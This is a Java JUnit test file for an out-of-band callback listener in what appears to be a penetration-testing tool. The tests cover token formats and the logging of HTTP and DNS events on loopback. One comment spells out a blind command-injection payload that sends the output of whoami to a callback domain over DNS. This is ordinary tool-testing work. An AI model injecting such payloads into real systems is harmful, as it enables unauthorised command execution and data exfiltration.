package com.harpoon;

import com.harpoon.core.OobEvent;
import com.harpoon.core.OobServer;
import org.junit.jupiter.api.Test;

import java.net.DatagramSocket;
import java.net.HttpURLConnection;
import java.net.ServerSocket;
import java.net.URI;
import java.util.List;

import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertTrue;

/** Yerel OOB dinleyicisinin token/URL biçimlerini ve HTTP olay kaydını doğrular. */
class OobServerTest {

    @Test
    void tokenAndUrlFormats() throws Exception {
        OobServer oob = new OobServer("oob.test.local", freeUdpPort(), freeTcpPort());
        String token = oob.newToken();
        assertEquals(16, token.length());
        assertTrue(token.chars().allMatch(c -> Character.isLowerCase(c) || Character.isDigit(c)));
        assertEquals(token + ".oob.test.local", oob.dnsHost(token));
        assertEquals("http://127.0.0.1:" + oob.httpPort() + "/oob/" + token, oob.httpUrl("127.0.0.1", token));
        assertFalse(oob.isRunning());
    }

    @Test
    void httpRequestIsRecordedAsEvent() throws Exception {
        OobServer oob = new OobServer("oob.test.local", freeUdpPort(), freeTcpPort());
        oob.start();
        try {
            assertTrue(oob.isRunning());
            String token = oob.newToken();
            String url = oob.httpUrl("127.0.0.1", token);

            HttpURLConnection conn = (HttpURLConnection) URI.create(url).toURL().openConnection();
            conn.setConnectTimeout(3000);
            conn.setReadTimeout(3000);
            assertEquals(200, conn.getResponseCode());
            conn.disconnect();

            List<OobEvent> events = waitForEvents(oob, token, 1, 3000);
            assertEquals(1, events.size());
            assertEquals("http", events.get(0).type());
            assertEquals(token, events.get(0).token());

            assertTrue(oob.allEvents().size() >= 1);
            oob.clear();
            assertTrue(oob.events(token).isEmpty());
            assertTrue(oob.allEvents().isEmpty());
        } finally {
            oob.close();
        }
        assertFalse(oob.isRunning());
    }

    @Test
    void isValidIPv4RejectsInvalidAndAcceptsValidAddresses() {
        assertTrue(OobServer.isValidIPv4("127.0.0.1"));
        assertTrue(OobServer.isValidIPv4("203.0.113.9"));
        assertFalse(OobServer.isValidIPv4(null));
        assertFalse(OobServer.isValidIPv4(""));
        assertFalse(OobServer.isValidIPv4("999.1.1.1"));
        assertFalse(OobServer.isValidIPv4("oob.example.com"));
        assertFalse(OobServer.isValidIPv4("1.2.3"));
    }

    @Test
    void perTokenEventQueueIsBoundedUnderFlood() throws Exception {
        OobServer oob = new OobServer("oob.test.local", freeUdpPort(), freeTcpPort());
        var addMethod = OobServer.class.getDeclaredMethod("addEvent", OobEvent.class);
        addMethod.setAccessible(true);
        for (int i = 0; i < 400; i++) {
            addMethod.invoke(oob, new OobEvent("tok1", "dns", "127.0.0.1", i, "q" + i));
        }
        List<OobEvent> tokEvents = oob.events("tok1");
        assertEquals(256, tokEvents.size(), "token başına olay kuyruğu 256 ile sınırlandırılmalı");
        assertEquals("q144", tokEvents.get(0).detail(), "en eski olaylar düşürülmeli");
        assertEquals("q399", tokEvents.get(255).detail(), "en yeni olay korunmalı");
    }

    @Test
    void aConnectionThatNeverFinishesItsRequestDoesNotBlockOtherCallbacks() throws Exception {
        try (OobServer oob = new OobServer("oob.test.local", freeUdpPort(), freeTcpPort(), "127.0.0.1", "127.0.0.1")) {
            oob.start();
            try (java.net.Socket silent = new java.net.Socket("127.0.0.1", oob.httpPort())) {
                // A port scanner or a target's raw TCP probe: bytes arrive, the request never ends.
                silent.getOutputStream().write("GET /oob/half".getBytes(java.nio.charset.StandardCharsets.US_ASCII));
                silent.getOutputStream().flush();

                String token = oob.newToken();
                HttpURLConnection conn = (HttpURLConnection) URI.create(oob.httpUrl("127.0.0.1", token)).toURL().openConnection();
                conn.setConnectTimeout(3000);
                conn.setReadTimeout(3000);
                assertEquals(200, conn.getResponseCode());
                conn.disconnect();
                assertEquals(1, waitForEvents(oob, token, 1, 3000).size());
            }
        }
    }

    @Test
    void dnsLabelsInFrontOfTheTokenAreRecordedUnderTheToken() throws Exception {
        try (OobServer oob = new OobServer("oob.test.local", freeUdpPort(), freeTcpPort(), "127.0.0.1", "127.0.0.1")) {
            oob.start();
            String token = oob.newToken();
            // Blind command injection: nslookup $(whoami).<token>.<domain>
            assertTrue(dns(oob.dnsPort(), "www-data.host1." + token + ".oob.test.local").length > 12);
            List<OobEvent> events = oob.events(token);
            assertEquals(1, events.size());
            assertTrue(events.get(0).detail().contains("www-data.host1." + token), events.get(0).detail());

        }
    }

    /** Sends an A query for {@code name} and returns the answer. */
    private static byte[] dns(int port, String name) throws Exception {
        var query = new java.io.ByteArrayOutputStream();
        query.writeBytes(new byte[]{1, 2, 1, 0, 0, 1, 0, 0, 0, 0, 0, 0});
        for (String label : name.split("\\.")) {
            query.write(label.length());
            query.writeBytes(label.getBytes(java.nio.charset.StandardCharsets.US_ASCII));
        }
        query.writeBytes(new byte[]{0, 0, 1, 0, 1});
        try (DatagramSocket socket = new DatagramSocket()) {
            socket.setSoTimeout(3000);
            socket.send(new java.net.DatagramPacket(query.toByteArray(), query.size(),
                    java.net.InetAddress.getLoopbackAddress(), port));
            var answer = new java.net.DatagramPacket(new byte[512], 512);
            socket.receive(answer);
            return java.util.Arrays.copyOf(answer.getData(), answer.getLength());
        }
    }

    private static List<OobEvent> waitForEvents(OobServer oob, String token, int min, long timeoutMs) throws InterruptedException {
        long deadline = System.currentTimeMillis() + timeoutMs;
        while (System.currentTimeMillis() < deadline) {
            List<OobEvent> events = oob.events(token);
            if (events.size() >= min) {
                return events;
            }
            Thread.sleep(50);
        }
        return oob.events(token);
    }

    private static int freeTcpPort() throws Exception {
        try (ServerSocket s = new ServerSocket(0)) {
            return s.getLocalPort();
        }
    }

    private static int freeUdpPort() throws Exception {
        try (DatagramSocket s = new DatagramSocket(0)) {
            return s.getLocalPort();
        }
    }

    // ---- which address the local listener binds to ----

    @Test
    void bindHostFallsBackToAPrivateAddressWhenTheHostNameIsLoopback() throws Exception {
        java.net.InetAddress loopback = java.net.InetAddress.getByAddress(new byte[]{127, 0, 0, 1});
        java.net.InetAddress lan = java.net.InetAddress.getByAddress(new byte[]{(byte) 192, (byte) 168, 1, 4});
        java.net.InetAddress bridge = java.net.InetAddress.getByAddress(new byte[]{10, 0, 0, 7});
        java.net.InetAddress publicIp = java.net.InetAddress.getByAddress(new byte[]{8, 8, 8, 8});
        java.net.InetAddress v6 = java.net.InetAddress.getByName("fe80::1");

        // A host name that resolves to a real address wins, as before.
        assertEquals("192.168.1.4", OobServer.pickBindHost(lan, bridge, java.util.List.of(bridge)));
        // Loopback host name (the usual macOS case): the outbound interface, so a container target can call back.
        assertEquals("192.168.1.4", OobServer.pickBindHost(loopback, lan, java.util.List.of(bridge, lan)));
        assertEquals("192.168.1.4", OobServer.pickBindHost(null, lan, java.util.List.of()));
        // No usable route: the first private IPv4 of an active interface.
        assertEquals("10.0.0.7", OobServer.pickBindHost(loopback, null, java.util.List.of(v6, publicIp, bridge, lan)));
        // A public address is never chosen automatically, and with nothing private it stays local.
        assertEquals("127.0.0.1", OobServer.pickBindHost(loopback, publicIp, java.util.List.of(publicIp, v6)));
        assertEquals("127.0.0.1", OobServer.pickBindHost(null, null, null));
    }
}
